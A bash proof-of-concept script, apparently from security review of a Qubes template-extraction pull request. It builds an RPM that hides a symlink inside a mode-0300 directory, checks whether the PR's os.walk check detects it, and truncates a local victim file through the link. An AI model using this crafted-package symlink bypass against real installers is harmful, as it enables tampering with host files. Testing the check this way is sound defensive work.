#!/bin/bash
# Does the walk in PR head 1657a8a see a symlink inside a template directory
# that tar leaves traversable but not readable (mode 0300)?
# Runs the same rpm2archive | tar pipeline as extract_rpm(), as a non-root user.
set -u
W=$(mktemp -d /tmp/rcac-hidden.XXXXXX)
chmod 755 "$W"
cd "$W" || exit 1
echo "### host $(hostname) boot_id $(cat /proc/sys/kernel/random/boot_id) $(date -u +%FT%TZ)"
echo "### $(tar --version | head -1); $(rpm --version); python3 $(python3 -c 'import platform; print(platform.python_version())')"
head -c 1984 /dev/zero | tr '\0' 'v' > victim
chmod 666 victim
mkdir -p rpmbuild
cat > hidden.spec <<EOF
Name: qubes-template-hidden
Version: 1.0
Release: 1
Summary: template directory with mode 0300 and a symlink inside
License: GPLv2
BuildArch: noarch
%define _binary_payload w9.gzdio
%define _build_id_links none
%description
test
%install
mkdir -p \$RPM_BUILD_ROOT/var/lib/qubes/vm-templates/hidden
ln -s $W/victim \$RPM_BUILD_ROOT/var/lib/qubes/vm-templates/hidden/root.img.part.00
%files
%attr(0300,-,-) %dir /var/lib/qubes/vm-templates/hidden
/var/lib/qubes/vm-templates/hidden/root.img.part.00
EOF
rpmbuild --define "_topdir $W/rpmbuild" -bb hidden.spec > build.log 2>&1 || { cat build.log; exit 1; }
RPM=$(find rpmbuild/RPMS -name '*.rpm')
rpm -qlvp "$RPM"
mkdir target
chmod 777 target
cat > run_as_user.py <<'PY'
import os, stat, subprocess, sys
rpm_path, target, name = sys.argv[1:4]
PATH_PREFIX = '/var/lib/qubes/vm-templates'
with open(rpm_path, 'rb') as pkg_f:
    with subprocess.Popen(['rpm2archive', '-'], stdin=pkg_f,
                          stdout=subprocess.PIPE) as rpm2archive:
        with subprocess.Popen([
            'tar', 'xz', '-C', target, f'.{PATH_PREFIX}/{name}/',
            '--exclude=root.img.part.?[!0]',
            '--exclude=root.img.part.[!0]0'
        ], stdin=rpm2archive.stdout, stdout=subprocess.DEVNULL) as tar:
            pass
print('uid', os.getuid(), 'rpm2archive rc', rpm2archive.returncode,
      'tar rc', tar.returncode)
tpl_dir = f'{target}/{PATH_PREFIX}/{name}'
print('template dir mode:', stat.filemode(os.lstat(tpl_dir).st_mode))
seen = []
refused = False
# the check of PR head 1657a8a
for dirpath, dirnames, filenames in os.walk(target):
    for entry in dirnames + filenames:
        entry_path = os.path.join(dirpath, entry)
        seen.append(os.path.relpath(entry_path, target))
        mode = os.lstat(entry_path).st_mode
        if not (stat.S_ISDIR(mode) or stat.S_ISREG(mode)):
            refused = True
print('entries the walk saw:', seen)
print('walk refused the package:', refused)
part_00_path = f'{tpl_dir}/root.img.part.00'
print('os.path.exists(root.img.part.00):', os.path.exists(part_00_path))
print('os.path.islink(root.img.part.00):', os.path.islink(part_00_path))
if not refused and os.path.exists(part_00_path):
    rc = subprocess.call(['truncate', '--size=512', part_00_path])
    print('truncate rc', rc)
PY
echo "victim before: $(stat -c %s victim) bytes"
runuser -u nobody -- python3 "$W/run_as_user.py" "$W/$RPM" "$W/target" hidden
echo "victim after: $(stat -c %s victim) bytes"
cd /
rm -rf "$W"
